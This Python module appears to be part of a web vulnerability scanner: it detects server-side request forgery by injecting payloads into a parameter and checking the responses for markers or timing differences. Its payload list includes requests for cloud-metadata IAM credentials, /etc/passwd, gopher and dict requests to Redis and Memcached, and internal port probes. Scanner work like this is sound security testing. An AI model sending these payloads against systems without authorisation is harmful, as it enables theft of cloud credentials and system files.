from loguru import logger as log

PAYLOADS = [
    ("http://127.0.0.1", ["connection refused", "root:x:0:0", "winerror 10061"]),
    ("http://localhost", ["connection refused", "winerror 10061"]),
    ("http://169.254.169.254/latest/meta-data/", ["ami-", "instance-id", "iam/"]),
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", ["AccessKeyId", "SecretAccessKey"]),
    ("http://127.0.0.1:22", ["ssh-", "connection refused", "winerror 10061"]),
    ("http://127.0.0.1:3306", ["mysql", "connection refused", "winerror 10061"]),
    ("http://127.0.0.1:6379", ["redis", "connection refused", "winerror 10061"]),
    ("http://[::1]", ["connection refused", "winerror 10061"]),
    ("file:///etc/passwd", ["root:x:0:0", "/bin/bash"]),
    ("file:///c:/windows/win.ini", ["[extensions]", "[fonts]"]),
    ("gopher://127.0.0.1:6379/_INFO", ["redis_version", "# Server"]),
    ("dict://127.0.0.1:11211/stat", ["STAT pid", "STAT uptime"]),
]

TIMING_PAYLOADS = [
    "http://127.0.0.1:9999",   # closed port -> fast reset/refusal
    "http://10.255.255.1",     # unreachable internal IP -> hangs
    "http://192.168.1.1",
    "http://172.16.0.1",
]


class SsrfDetector:
    def __init__(self, requester, cfg):
        self.req = requester
        self.cfg = cfg

    async def _send(self, method, url, param, payload, params):
        p = dict(params)
        p[param] = payload
        if method == "GET":
            return await self.req.request("GET", url, params=p)
        return await self.req.request(method, url, data=p)

    async def _baseline(self, method, url, param, params):
        for _ in range(3):
            r = await self._send(method, url, param, "test", params)
            if r:
                return r
        return None

    async def scan(self, method, url, param, params) -> list:
        findings = []
        baseline = await self._baseline(method, url, param, params)
        if not baseline:
            return findings
        base_time = baseline["elapsed"]
        base_text = baseline["text"]
        base_low = base_text.lower()

        # 1. Output-based detection (scrub echoed payload to avoid reflection FPs)
        for payload, markers in PAYLOADS:
            r = await self._send(method, url, param, payload, params)
            if not r:
                continue
            scrubbed_low = r["text"].replace(payload, "").lower()
            for marker in markers:
                ml = marker.lower()
                if ml in scrubbed_low and ml not in base_low:
                    findings.append({
                        "param": param,
                        "type": "ssrf",
                        "payload": payload,
                        "detection": "output",
                        "marker": marker,
                        "url": url,
                        "method": method,
                    })
                    log.success(f"[ssrf] param={param} payload={payload} marker={marker}")
                    return findings

        # 2. Timing-based detection (unreachable internal IP -> delay)
        for payload in TIMING_PAYLOADS:
            r = await self._send(method, url, param, payload, params)
            if not r:
                continue
            delta = r["elapsed"] - base_time
            if delta > 1.5:
                findings.append({
                    "param": param,
                    "type": "ssrf",
                    "payload": payload,
                    "detection": "time-based",
                    "delay": round(delta, 2),
                    "url": url,
                    "method": method,
                })
                log.success(f"[ssrf] param={param} payload={payload} delay={delta:.2f}s")
                return findings

        return findings
